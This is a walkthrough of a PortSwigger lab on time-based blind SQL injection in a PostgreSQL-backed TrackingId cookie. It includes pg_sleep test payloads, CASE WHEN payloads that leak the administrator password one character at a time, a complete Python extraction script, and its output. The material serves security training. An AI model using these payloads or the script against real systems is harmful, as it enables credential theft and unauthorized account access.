[Lab: Blind SQL injection with time delays and information retrieval](https://portswigger.net/web-security/sql-injection/blind/lab-time-delays-info-retrieval)  


## Goal
Exploit a Time-Based Blind SQL Injection vulnerability in the TrackingId cookie to retrieve the administrator's password using Python.

## Step-by-Step Process

### 1. Identify the SQL Injection
- Open the lab and intercept the request using Burp Suite.
- Locate the TrackingId cookie.
- Test PostgreSQL's pg_sleep() function to confirm time-based SQL injection.

A successful time delay confirms the vulnerability.

**Test payload:**

'|| (pg_sleep(10)) ||'

### 2. Determine Password Length
Use the `LENGTH()` function to find the administrator's password length.

```sql
'|| (SELECT CASE WHEN (LENGTH((select password from users where username='administrator')) ={i}) THEN pg_sleep(3) ELSE pg_sleep(0) END ) ||'
```

**Result:** The password contains 20 characters.

### 3. Extract the Password
Use `SUBSTRING()` to test each character at every password position.

```sql
'|| (SELECT CASE WHEN (SUBSTRING((SELECT password from users where username='administrator'), {i}, 1) = '{char}') THEN pg_sleep(3) ELSE pg_sleep(0) END ) ||'
```

- Test lowercase letters (`a-z`) and digits (`0-9`).
- Use pg_sleep(3) when the tested length matches.
- Measure response time using r.elapsed.total_seconds().
- Repeat for all 20 positions.

**Result:** The password is `09wf4xv06738ka78ygia`.

### 4. Automate Password Extraction Using Python
- Use Python's `requests` library to send HTTP requests.
- `get_length()` identifies the password length using `LENGTH()`.
- `get_data()` extracts each character using `SUBSTRING()`.
- The script checks HTTP status codes and combines the correct characters.

**Python Code:**
```
import requests
url = 'https://0a4200eb03f940cd81dea20c00c90040.web-security-academy.net/filter?category=Gifts'
characters = '0123456789abcdefghijklmnopqrstuvwxyz'

def get_length():
    for i in range(1,101):
        cookie = {'TrackingId':'', 'session':'DhTeKZGsiZehzYyD206emyhbvLit7Hod'}
        payload = f"'|| (SELECT CASE WHEN (LENGTH((select password from users where username='administrator')) ={i}) THEN pg_sleep(3) ELSE pg_sleep(0) END ) ||'"
        cookie['TrackingId'] = cookie['TrackingId'] + payload
        r = requests.get(url,cookies=cookie)
        
        if r.elapsed.total_seconds() > 3:
            return i

def get_data(length):
    temp = ''
    for i in range(1,length+1):
        for char in characters:
            cookie = {'TrackingId':'', 'session':'DhTeKZGsiZehzYyD206emyhbvLit7Hod'}
            payload = f"'|| (SELECT CASE WHEN (SUBSTRING((SELECT password from users where username='administrator'), {i}, 1) = '{char}') THEN pg_sleep(3) ELSE pg_sleep(0) END ) ||'"
            cookie['TrackingId'] = cookie['TrackingId'] + payload            
            r = requests.get(url,cookies=cookie)
                    
            if r.elapsed.total_seconds() > 3:
                print('\r' + temp)
                temp += char
                break
    return temp

length = get_length()
print(f"Password Length: {length}")
print("Dumping Data ... Please be Patient...") 
data = get_data(length)
print(f"Got it ! : {data}")

```

**Output:**
```
Password Length: 20
Dumping Data ... Please be Patient...

0
09
09w
09wf
09wf4
09wf4x
09wf4xv
09wf4xv0
09wf4xv06
09wf4xv067
09wf4xv0673
09wf4xv06738
09wf4xv06738k
09wf4xv06738ka
09wf4xv06738ka7
09wf4xv06738ka78
09wf4xv06738ka78y
09wf4xv06738ka78yg
09wf4xv06738ka78ygi
Got it ! : 09wf4xv06738ka78ygia
```

### 5. Log in as Administrator
- Open the My Account page.
- Enter the username `administrator`.
- Enter the extracted password `09wf4xv06738ka78ygia`.
- Verify successful administrator access.

## Key Takeaways
- Time-Based Blind SQL Injection.
- PostgreSQL pg_sleep() function.
- SQL LENGTH() and SUBSTRING() functions.
- Conditional logic using CASE WHEN.
- Python requests library for automation.
- Password extraction through HTTP response timing.

## Lab Information
- **Vulnerability:** Blind SQL Injection
- **Attack Type:** Time-Based
- **Database:** PostgreSQL
- **Tools:** Burp Suite, Python, Requests
